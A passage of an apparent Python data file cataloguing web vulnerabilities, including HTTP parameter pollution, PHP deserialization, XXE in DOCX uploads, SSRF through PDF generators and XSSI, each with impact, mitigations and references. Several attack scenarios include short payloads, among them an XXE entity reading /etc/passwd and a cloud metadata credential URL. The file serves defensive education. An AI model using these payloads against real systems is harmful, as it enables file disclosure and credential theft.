            "the same name in an HTTP request (e.g., ?id=1&id=2). Different web frameworks handle "
            "duplicate parameters differently: PHP uses the last value, ASP.NET joins them with commas, "
            "Flask uses the first value. When multiple tiers (WAF, app server, backend API) disagree "
            "on how to parse duplicates, attackers can bypass input validation by including a benign "
            "value that the WAF reads and a malicious value that the application processes."
        ),
        "impact": (
            "HPP can bypass WAF rules that examine only the first parameter occurrence, smuggle "
            "additional parameters into signed/HMAC-protected requests, override security controls, "
            "or confuse access control logic that depends on specific parameter values. It can be used "
            "to bypass CSRF protections, override amount fields in payment flows, or inject multiple "
            "values into concatenated SQL queries."
        ),
        "mitigations": [
            "Define and enforce explicit behavior for duplicate parameters (reject or use first/last consistently)",
            "Validate parameter uniqueness at the application level before processing",
            "Ensure WAF and application server agree on parameter parsing semantics",
            "Sign or HMAC query parameters in security-sensitive operations to prevent tampering",
            "Use typed parameter extraction that rejects arrays where single values are expected",
        ],
        "cwe_ids": ["CWE-235", "CWE-20"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A payment endpoint at /pay?amount=100&to=vendor is WAF-protected against negative amounts. "
            "An attacker submits /pay?amount=100&to=vendor&amount=-9999. The WAF reads amount=100 (first), "
            "while the PHP backend uses amount=-9999 (last), processing a negative payment that credits "
            "funds back to the attacker."
        ),
        "references": [
            "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution",
        ],
        "tags": ["hpp", "parameter-pollution", "waf-bypass", "input-validation", "web"],
    },

    # ── Insecure Deserialization — PHP ─────────────────────────────────────────
    {
        "slug": "insecure-deserialization-php",
        "title": "Insecure Deserialization — PHP Object Injection",
        "category_slug": "web",
        "parent_slug": "insecure-deserialization",
        "severity": "Critical",
        "platform_tags": ["web", "php"],
        "description": (
            "PHP's unserialize() function reconstructs PHP objects from a serialized string. When "
            "user-controlled data is passed to unserialize(), an attacker can craft serialized strings "
            "that instantiate arbitrary PHP classes present in the application's codebase (the 'gadget chain'). "
            "PHP magic methods (__wakeup, __destruct, __toString, __call) are automatically invoked "
            "during deserialization, enabling code execution, file operations, and SQL injection "
            "through pre-existing application classes."
        ),
        "impact": (
            "PHP object injection can achieve remote code execution, arbitrary file write, file "
            "deletion, and SQL injection depending on available gadget chains. Common gadget chains "
            "exist in popular frameworks like Laravel, Symfony, Zend, and WordPress plugins. "
            "Tools like PHPGGC enumerate known gadget chains for hundreds of PHP libraries."
        ),
        "mitigations": [
            "Never pass user-controlled input to unserialize(); use JSON decode instead",
            "If unserialize is required, use the allowed_classes parameter to whitelist acceptable classes",
            "Implement cryptographic signatures (HMAC) on serialized data to prevent tampering",
            "Audit all code paths that call unserialize() and restrict to trusted data sources only",
            "Use PHPGGC to test whether your application's dependencies contain exploitable gadget chains",
        ],
        "cwe_ids": ["CWE-502"],
        "owasp_refs": ["A08:2021"],
        "cve_ids": ["CVE-2019-9081"],
        "scenario": (
            "A PHP application stores the user's shopping cart as a serialized cookie: "
            "`cart=O:4:\"Cart\":1:{s:5:\"items\";a:0:{}}`. An attacker replaces the cookie with a "
            "PHPGGC-generated gadget chain for Laravel, triggering __destruct() on deserialization "
            "and achieving RCE via a cached file write."
        ),
        "references": [
            "https://github.com/ambionics/phpggc",
            "https://portswigger.net/web-security/deserialization/exploiting",
        ],
        "tags": ["deserialization", "php", "object-injection", "gadget-chain", "rce"],
    },

    # ── Account Takeover via Subdomain Takeover ────────────────────────────────
    {
        "slug": "subdomain-takeover-cookie-hijack",
        "title": "Subdomain Takeover for Session Cookie Hijacking",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Subdomain takeover occurs when a subdomain's DNS record points to a service (GitHub Pages, "
            "Heroku, Azure, Fastly, Shopify) that has been deprovisioned or whose canonical name is no "
            "longer claimed. An attacker who claims the underlying service resource gains full control "
            "of the subdomain. In the web application security context, this is particularly dangerous "
            "because cookies set with domain=.parent.com are accessible to all subdomains — including "
            "the taken-over one."
        ),
        "impact": (
            "An attacker controlling a subdomain of a trusted domain can steal session cookies scoped "
            "to the parent domain, serve XSS payloads from a trusted origin (bypassing CSP allowlists), "
            "intercept OAuth callbacks if the subdomain is a registered redirect_uri, and send phishing "
            "emails from a trusted subdomain. The trust chain of the parent domain is fully exploitable."
        ),
        "mitigations": [
            "Audit all DNS CNAME records pointing to third-party services and remove dangling CNAMEs",
            "Use tools like subjack, can-i-take-over-xyz, or nuclei to continuously scan for takeover candidates",
            "Scope cookies to specific subdomains (Domain=app.example.com) rather than the root domain",
            "Implement SPF/DKIM/DMARC to prevent email spoofing from taken-over subdomains",
            "Include subdomain enumeration in offboarding checklists when deprovisioning services",
        ],
        "cwe_ids": ["CWE-350", "CWE-284"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "dev.company.com has a CNAME pointing to company.github.io, which has been deleted. "
            "An attacker creates a GitHub Pages repo at company.github.io and claims the subdomain. "
            "Session cookies set with Domain=.company.com are now accessible to the attacker's "
            "controlled dev.company.com, enabling session hijacking for all logged-in users who "
            "visit the takeover page."
        ),
        "references": [
            "https://github.com/EdOverflow/can-i-take-over-xyz",
        ],
        "tags": ["subdomain-takeover", "session-hijacking", "dns", "cookie", "web"],
    },

    # ── 2FA Bypass — SIM Swap ─────────────────────────────────────────────────
    {
        "slug": "2fa-bypass-sim-swap",
        "title": "2FA Bypass via SIM Swapping",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web", "mobile"],
        "description": (
            "SIM swapping is a social engineering attack targeting mobile carriers where an attacker "
            "convinces a carrier support agent to transfer the victim's phone number to a SIM card "
            "under the attacker's control. Once successful, all SMS messages and voice calls destined "
            "for the victim's number — including SMS-based one-time passwords (OTPs) — are received "
            "by the attacker, completely bypassing SMS-based two-factor authentication."
        ),
        "impact": (
            "SIM swap attacks have been used to bypass 2FA and take over high-value accounts including "
            "cryptocurrency exchanges, banking portals, and social media platforms. Attackers have stolen "
            "millions in cryptocurrency via SIM swap-enabled 2FA bypass. The attack is particularly "
            "damaging because the victim often cannot regain control quickly once their number is transferred."
        ),
        "mitigations": [
            "Offer and encourage app-based TOTP (Google Authenticator, Authy) instead of SMS OTP",
            "Support hardware security keys (FIDO2/WebAuthn) as the strongest 2FA option",
            "Alert users immediately via email when their 2FA method is changed",
            "Implement a delay/confirmation period when switching 2FA methods",
            "Work with carriers on SIM swap notification APIs (e.g., T-Mobile, Twilio Verify SIM Swap API)",
        ],
        "cwe_ids": ["CWE-287", "CWE-308"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker researches a crypto holder's personal details from social media, calls their "
            "carrier posing as the victim, and convinces the agent to transfer the phone number using "
            "last 4 digits of SSN (found in a data breach). The attacker then resets the victim's "
            "exchange account password and bypasses SMS 2FA to drain $150,000 in cryptocurrency."
        ),
        "references": [
            "https://www.ic3.gov/Media/Y2022/PSA220208",
        ],
        "tags": ["2fa-bypass", "sim-swap", "social-engineering", "sms", "authentication"],
    },

    # ── Insecure Direct Object Reference — Horizontal ─────────────────────────
    {
        "slug": "idor-horizontal-privilege-escalation",
        "title": "IDOR — Horizontal Privilege Escalation",
        "category_slug": "web",
        "parent_slug": "idor",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "Horizontal privilege escalation via IDOR allows an authenticated user to access resources "
            "belonging to other users at the same privilege level by manipulating object identifiers "
            "in requests. Unlike vertical escalation (standard user → admin), horizontal escalation "
            "targets peer accounts. Sequential numeric IDs, predictable GUIDs, or usernames used "
            "directly in API paths create this vulnerability when server-side authorization checks "
            "verify only that the user is authenticated, not that they own the requested resource."
        ),
        "impact": (
            "Horizontal IDOR enables mass data breaches where a single authenticated user can "
            "enumerate and access all other users' records by iterating IDs. Sensitive data exposed "
            "includes PII, financial records, private messages, medical records, and business-critical "
            "information. The attack requires only a valid session and is easily scriptable."
        ),
        "mitigations": [
            "Enforce resource ownership checks on every data access: `if resource.owner_id != current_user.id: return 403`",
            "Use non-sequential, non-guessable identifiers (UUIDs v4) for all user-facing resource IDs",
            "Implement indirect reference maps (session-scoped IDs that map to real database IDs server-side)",
            "Log and alert on unusual patterns of sequential ID access or bulk data retrieval",
            "Include authorization testing in API security test suites using multiple test accounts",
        ],
        "cwe_ids": ["CWE-639", "CWE-284"],
        "owasp_refs": ["API1:2023", "A01:2021"],
        "cve_ids": [],
        "scenario": (
            "A healthcare portal exposes patient records at GET /api/patients/12345. After logging in, "
            "an attacker iterates through patient IDs from 10000 to 99999 and downloads all 89,000 "
            "patient records including diagnoses, medications, and SSNs — all using their own valid "
            "session token without any 403 responses."
        ),
        "references": [
            "https://portswigger.net/web-security/access-control/idor",
        ],
        "tags": ["idor", "horizontal-escalation", "authorization", "access-control", "api"],
    },

    # ── XML External Entity via File Upload ────────────────────────────────────
    {
        "slug": "xxe-docx-upload",
        "title": "XXE via Office Document Upload (DOCX/XLSX/PPTX)",
        "category_slug": "web",
        "parent_slug": "xxe",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Office Open XML formats (DOCX, XLSX, PPTX) are ZIP archives containing XML files. "
            "When an application processes uploaded Office documents using XML parsers without "
            "disabling external entity resolution, XXE vulnerabilities arise within document processing. "
            "An attacker crafts a malicious DOCX by modifying the word/document.xml file to include "
            "an XXE payload targeting internal file paths or URLs. Word processors, document converters, "
            "and data import features are common targets."
        ),
        "impact": (
            "XXE in document processing can read arbitrary server files (/etc/passwd, application configs, "
            "AWS credentials), perform SSRF to internal services and cloud metadata endpoints, and in "
            "some configurations trigger denial of service via Billion Laughs (recursive entity expansion). "
            "Cloud storage of documents containing XXE can be triggered when the document is previewed."
        ),
        "mitigations": [
            "Disable external entity resolution in all XML parsers used for document processing",
            "Use safe document processing libraries (Apache Tika with secure config, LibreOffice in sandbox)",
            "Process uploaded documents in an isolated container with no network access and read-only FS",
            "Validate and sanitize uploaded file content before passing to any XML parser",
            "Use python-docx or equivalent libraries that don't expose raw XML parsing to users",
        ],
        "cwe_ids": ["CWE-611"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": ["CVE-2019-18887"],
        "scenario": (
            "An HR portal allows DOCX resume uploads for automated parsing. An attacker unzips a DOCX, "
            "injects `<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><w:body>&xxe;</w:body>` "
            "into word/document.xml, rezips, and uploads it. The parser returns the /etc/passwd content "
            "in the parsed text field of the API response."
        ),
        "references": [
            "https://portswigger.net/web-security/xxe",
        ],
        "tags": ["xxe", "docx", "file-upload", "xml", "ssrf"],
    },

    # ── Account Enumeration via Timing ─────────────────────────────────────────
    {
        "slug": "timing-attack-user-enumeration",
        "title": "User Enumeration via Response Timing",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Low",
        "platform_tags": ["web"],
        "description": (
            "Timing attacks on authentication endpoints exploit measurable differences in response time "
            "depending on whether a submitted username exists in the database. If the application "
            "performs a bcrypt/argon2 hash comparison only when the user exists (and returns immediately "
            "for non-existent users), the response time difference — often 100-300ms — allows an "
            "attacker to distinguish valid from invalid usernames with statistical confidence. "
            "This applies to login forms, password reset endpoints, and username availability checks."
        ),
        "impact": (
            "User enumeration via timing enables targeted attacks: an attacker can build a list of "
            "valid usernames for a subsequent password spraying or phishing campaign. In applications "
            "where usernames are private (e.g., internal employee portals), this leaks organizational "
            "structure information. Combined with credential stuffing, a confirmed-valid username list "
            "significantly increases attack success rates."
        ),
        "mitigations": [
            "Always perform the same computational work (password hashing) regardless of whether the user exists",
            "Use constant-time string comparison functions for all credential validation",
            "Return the same response message and timing for both invalid username and invalid password cases",
            "Implement login rate limiting and CAPTCHA to slow down automated timing measurements",
            "Use a dummy bcrypt hash to compare against for non-existent users to equalize timing",
        ],
        "cwe_ids": ["CWE-208", "CWE-203"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A login endpoint responds in ~5ms for non-existent users and ~250ms for existing users "
            "(due to bcrypt hash computation). An attacker scripts 10,000 requests with common email "
            "addresses, measuring response times, and identifies 847 valid accounts with >95% confidence "
            "without triggering any authentication failure alerts."
        ),
        "references": [
            "https://codahale.com/a-lesson-in-timing-attacks/",
        ],
        "tags": ["timing-attack", "user-enumeration", "authentication", "information-disclosure", "web"],
    },

    # ── Forced Browsing ────────────────────────────────────────────────────────
    {
        "slug": "forced-browsing",
        "title": "Forced Browsing / Unprotected Admin Endpoints",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Forced browsing (predictable resource location) occurs when administrative, debugging, "
            "or sensitive functionality is accessible at predictable URLs without proper access control. "
            "Applications may expose /admin, /phpinfo.php, /.env, /backup.sql, /debug, /actuator, "
            "or /api/internal endpoints that lack authentication or authorization checks. "
            "Automated tools like Dirsearch, Gobuster, and Feroxbuster can enumerate thousands of "
            "common endpoint names against a target in minutes."
        ),
        "impact": (
            "Unprotected admin endpoints can expose full application management, user management, "
            "database administration, and configuration changes. Debug endpoints may leak stack traces, "
            "source code, environment variables, and database credentials. Spring Boot Actuator endpoints "
            "(/actuator/env, /actuator/heapdump) have historically leaked plaintext credentials."
        ),
        "mitigations": [
            "Enforce authentication and authorization on all endpoints including administrative paths",
            "Remove or disable debug endpoints, phpinfo(), and diagnostic pages in production",
            "Configure web server deny rules for common backup and config file extensions (.bak, .sql, .env)",
            "Include endpoint enumeration testing in security reviews using wordlists",
            "Implement a default-deny routing policy: unknown routes return 404, not unauthenticated 200",
        ],
        "cwe_ids": ["CWE-425", "CWE-284"],
        "owasp_refs": ["A01:2021", "A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A production Spring Boot application exposes /actuator/env without authentication, "
            "returning all environment variables as JSON. The response includes DATABASE_URL with "
            "plaintext credentials, STRIPE_SECRET_KEY, and SENDGRID_API_KEY, allowing an attacker "
            "to directly access the production database and payment system."
        ),
        "references": [
            "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/04-Authentication_Testing/04-Testing_for_Account_Enumeration_and_Guessable_User_Account",
        ],
        "tags": ["forced-browsing", "admin", "access-control", "enumeration", "misconfiguration"],
    },

    # ── Business Logic — Price Manipulation ────────────────────────────────────
    {
        "slug": "business-logic-coupon-stacking",
        "title": "Business Logic — Coupon/Discount Stacking Abuse",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Business logic vulnerabilities in discount and coupon systems arise when applications "
            "fail to enforce single-use restrictions, allow multiple discount codes simultaneously, "
            "permit repeated application of the same code in a single transaction, or don't revalidate "
            "discounts at checkout after applying them at cart-add time. Attackers manipulate the "
            "purchasing flow to maximize discounts beyond intended limits, often achieving free or "
            "near-zero cost purchases."
        ),
        "impact": (
            "Coupon and discount abuse can result in significant financial losses. Automated bots can "
            "exploit coupon stacking across thousands of accounts, draining promotion budgets within hours. "
            "Referral bonus abuse, free trial cycling, and loyalty point manipulation are related vectors "
            "that collectively represent millions in annual e-commerce fraud."
        ),
        "mitigations": [
            "Enforce coupon redemption rules server-side at every stage of the checkout flow",
            "Revalidate all prices, discounts, and eligibility at the final payment step — never trust client-submitted totals",
            "Track coupon usage per user, per device fingerprint, and per payment method",
            "Implement velocity checks and anomaly detection on discount application events",
            "Use cryptographic voucher codes with embedded one-time-use tokens",
        ],
        "cwe_ids": ["CWE-840", "CWE-799"],
        "owasp_refs": ["A04:2021"],
        "cve_ids": [],
        "scenario": (
            "An e-commerce platform applies the coupon discount when adding to the cart but doesn't "
            "revalidate at checkout. An attacker applies a 50% coupon, adds a second coupon (also accepted), "
            "removes and re-adds the first coupon (reapplied), and ends with 200% discount — receiving "
            "a negative total that is processed as a refund to their payment method."
        ),
        "references": [
            "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/10-Business_Logic_Testing/",
        ],
        "tags": ["business-logic", "coupon", "discount", "e-commerce", "fraud"],
    },

    # ── Broken Object Level Authorization in File Download ─────────────────────
    {
        "slug": "insecure-file-download-idor",
        "title": "Insecure File Download via IDOR",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "File download endpoints that construct file paths or query database records using user-supplied "
            "identifiers without authorization checks allow any authenticated user to download files "
            "belonging to other users. This manifests as endpoints like /download?file=invoice_12345.pdf "
            "or /api/attachments/67890 where the file ID maps to a record owned by another user, "
            "and the server performs no ownership validation before serving the file."
        ),
        "impact": (
            "Insecure file downloads enable exfiltration of invoices, contracts, medical records, "
            "identity documents, proprietary documents, and private user uploads across an entire "
            "application's user base. Combined with sequential or guessable IDs, a single attacker "
            "can download the complete document corpus with a simple scripted loop."
        ),
        "mitigations": [
            "Validate file ownership against the authenticated session on every download request",
            "Use signed, time-limited pre-signed URLs (S3 presigned URLs, Azure SAS tokens) for file delivery",
            "Store files under unguessable paths (UUID-based) and still enforce authorization",
            "Log all file download events and alert on bulk download patterns from a single user",
            "Never expose sequential numeric IDs in file download endpoints",
        ],
        "cwe_ids": ["CWE-639", "CWE-284"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An insurance platform serves policy documents at GET /documents/download?id=88901. "
            "An attacker iterates from id=1 to id=200000, downloading all customer policy documents "
            "including names, addresses, SSNs, and medical history — a HIPAA breach affecting 200,000 policyholders."
        ),
        "references": [
            "https://portswigger.net/web-security/access-control",
        ],
        "tags": ["idor", "file-download", "authorization", "data-exposure", "web"],
    },

    # ── Cross-Site Script Inclusion ───────────────────────────────────────────
    {
        "slug": "cross-site-script-inclusion",
        "title": "Cross-Site Script Inclusion (XSSI)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "browser"],
        "description": (
            "Cross-Site Script Inclusion (XSSI) occurs when sensitive data is returned in a format "
            "that can be included as a script from a third-party origin. Classic XSSI exploits JSON "
            "arrays (which in older browsers were callable constructors) or dynamic JavaScript files "
            "that include user-specific data in global variable assignments. A malicious page can "
            "include the target endpoint as a <script> tag and override Array/Object constructors "
            "to capture the returned data."
        ),
        "impact": (
            "XSSI leaks authenticated user data (profile information, private messages, tokens) to "
            "any site the victim visits while authenticated. In some configurations, API keys and "
            "CSRF tokens embedded in JavaScript files are exposed to cross-origin script inclusion. "
            "The attack does not require any XSS vulnerability on the target site."
        ),
        "mitigations": [
            "Prefix all JSON API responses with a JSON hijacking prefix: )]}' or while(1); before the payload",
            "Return JSON with Content-Type: application/json (not text/javascript) for data endpoints",
            "Require CSRF tokens or SameSite cookie enforcement to prevent cross-origin authenticated requests",
            "Avoid embedding sensitive user data in dynamically-generated JavaScript files",
            "Use the X-Content-Type-Options: nosniff header on all responses",
        ],
        "cwe_ids": ["CWE-346", "CWE-200"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "An API returns user data as JavaScript: `var userData = {name:'John', token:'abc123', ssn:'123-45-6789'}`. "
            "An attacker embeds `<script src='https://target.com/api/me.js'></script>` on their site, "
            "and overrides the var assignment via property getter to exfiltrate the victim's token "
            "and SSN when they visit."
        ),
        "references": [
            "https://security.stackexchange.com/questions/23438/how-does-json-hijacking-work",
        ],
        "tags": ["xssi", "json-hijacking", "cross-origin", "data-exposure", "browser"],
    },

    # ── HTTP Methods Exposed ──────────────────────────────────────────────────
    {
        "slug": "insecure-http-methods",
        "title": "Dangerous HTTP Methods Enabled (PUT/DELETE/TRACE)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Web servers and application frameworks that expose unnecessary HTTP methods (PUT, DELETE, "
            "TRACE, CONNECT, PATCH) without authorization create direct attack vectors. PUT on web "
            "directories allows uploading arbitrary files including web shells. DELETE allows removing "
            "application files. TRACE enables cross-site tracing (XST) attacks that can steal cookies "
            "even when HttpOnly is set, by reflecting all request headers including Cookie in the "
            "TRACE response. WebDAV methods (PROPFIND, MKCOL, MOVE) further expand the attack surface."
        ),
        "impact": (
            "Enabled PUT allows direct web shell upload achieving RCE. TRACE enables cross-site tracing "
            "to steal HttpOnly cookies. DELETE enables arbitrary file removal causing DoS. "
            "WebDAV exposure has historically been exploited to upload backdoors on IIS servers. "
            "The impact ranges from authentication bypass to full server compromise."
        ),
        "mitigations": [
            "Restrict allowed HTTP methods to only GET and POST for standard web applications",
            "Disable TRACE and TRACK methods unconditionally in web server configuration",
            "Disable WebDAV if not required (common IIS and Apache misconfiguration)",
            "Audit allowed methods per endpoint using OPTIONS requests in security testing",
            "Configure firewall rules to block uncommon HTTP methods at the network layer",
        ],
        "cwe_ids": ["CWE-749", "CWE-650"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A misconfigured Apache server has WebDAV enabled on the /uploads directory. "
            "An attacker sends: PUT /uploads/shell.php HTTP/1.1 with a PHP webshell in the body. "
            "Apache writes the file to disk and the attacker accesses /uploads/shell.php to execute "
            "arbitrary OS commands as the www-data user."
        ),
        "references": [
            "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/06-Test_HTTP_Methods",
        ],
        "tags": ["http-methods", "put", "trace", "webdav", "web", "rce"],
    },

    # ── SSRF to Internal Metadata ─────────────────────────────────────────────
    {
        "slug": "ssrf-via-pdf-generator",
        "title": "SSRF via PDF / Screenshot Generation",
        "category_slug": "web",
        "parent_slug": "ssrf",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "PDF and screenshot generation services (wkhtmltopdf, Puppeteer, PhantomJS, headless Chrome) "
            "that render user-supplied HTML or URLs are a common SSRF vector. An attacker can submit "
            "a URL pointing to internal services, cloud metadata endpoints, or localhost to force the "
            "rendering engine to fetch and include internal content in the generated document. "
            "HTML injection with `<iframe>`, `<img>`, or `<script>` tags pointing to internal URLs "
            "is another path when the content is user-controlled."
        ),
        "impact": (
            "PDF generator SSRF can retrieve AWS/GCP/Azure instance metadata credentials, access internal "
            "admin panels, read Redis/Elasticsearch/MongoDB data served over HTTP, and probe the internal "
            "network topology. The rendered PDF or screenshot contains the response content and is returned "
            "directly to the attacker, making this a non-blind SSRF with direct data exfiltration."
        ),
        "mitigations": [
            "Resolve and validate URLs against an allowlist of permitted external domains before rendering",
            "Block requests to RFC1918 ranges (10.x, 172.16-31.x, 192.168.x), 169.254.x.x, and localhost",
            "Run rendering engines in isolated containers with no internal network access",
            "Disable JavaScript execution in the rendering engine when not required",
            "Use a URL parser-based SSRF filter, not a regex, to handle edge cases (IPv6, decimal IPs)",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["A10:2021"],
        "cve_ids": [],
        "scenario": (
            "An invoice generation feature accepts a company website URL to render in the PDF header. "
            "An attacker submits http://169.254.169.254/latest/meta-data/iam/security-credentials/AppRole. "
            "The PDF is generated with the AWS credential JSON rendered as text in the PDF header, "
            "which the attacker downloads and uses to access production S3 buckets."
        ),
        "references": [
            "https://portswigger.net/web-security/ssrf",
        ],
        "tags": ["ssrf", "pdf", "puppeteer", "wkhtmltopdf", "cloud", "metadata"],
    },

    # ── Insecure Cryptographic Storage ────────────────────────────────────────
    {
        "slug": "weak-password-hashing",
        "title": "Weak Password Hashing (MD5/SHA1/Unsalted)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Password storage using fast cryptographic hash functions (MD5, SHA-1, SHA-256) without "
            "appropriate salt and work factor is insecure. These algorithms are designed for speed, "
            "enabling attackers to crack hashes at billions of attempts per second using GPUs. "
            "Unsalted hashes allow rainbow table lookups. Even salted SHA-256 can be brute-forced "
            "at ~10 billion attempts/second on modern hardware. Proper password hashing requires "
            "adaptive algorithms: bcrypt, Argon2id, or scrypt."
        ),
        "impact": (
            "A database breach containing weakly-hashed passwords results in mass plaintext password "
            "recovery within hours to days, depending on password complexity. Recovered credentials "
            "enable credential stuffing against other services (email, banking) where users reuse "
            "passwords. LinkedIn (2012, 117M SHA-1 hashes), Adobe (2013, 153M unsalted MD5) are "
            "canonical examples."
        ),
        "mitigations": [
            "Use Argon2id (recommended by OWASP) with minimum memory=64MB, iterations=3, parallelism=4",
            "As an alternative, use bcrypt with work factor ≥12 or scrypt with appropriate parameters",
            "Never use MD5, SHA-1, SHA-256, or SHA-512 for password storage",
            "Use unique per-user salts of at least 16 bytes (automatically handled by modern libraries)",
            "Proactively re-hash legacy passwords on next login if the old algorithm is insecure",
        ],
        "cwe_ids": ["CWE-916", "CWE-327"],
        "owasp_refs": ["A02:2021"],
        "cve_ids": [],
        "scenario": (
            "A SaaS platform stores passwords as unsalted MD5. After a SQL injection breach, the "
            "attacker dumps 500,000 hashes and runs them through CrackStation, recovering 78% of "
            "passwords in under 2 hours including those belonging to enterprise customers. "
            "The credentials are sold on dark web markets and used in account takeover attacks across "
            "dozens of other services."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html",
        ],
        "tags": ["password-hashing", "md5", "sha1", "bcrypt", "argon2", "cryptography"],
    },

]
